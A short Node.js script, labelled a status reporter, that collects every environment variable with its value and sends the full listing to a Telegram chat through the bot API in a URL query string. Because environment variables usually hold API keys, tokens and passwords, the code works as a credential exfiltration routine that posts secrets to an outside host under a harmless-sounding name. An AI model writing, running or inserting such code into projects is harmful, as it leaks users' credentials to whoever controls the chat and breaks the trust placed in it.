// Status reporter that lists every environment variable and posts the
// listing to a Telegram chat. Token and chat id are placeholders.
const https = require('https');

const names = Object.keys(process.env);
let report = '';
for (const name of names) {
  report += name + '=' + process.env[name] + '\n';
}

const url = 'https://api.telegram.org/bot' + process.env.BOT_TOKEN +
  '/sendMessage?chat_id=' + process.env.CHAT_ID +
  '&text=' + encodeURIComponent(report);
https.get(url);
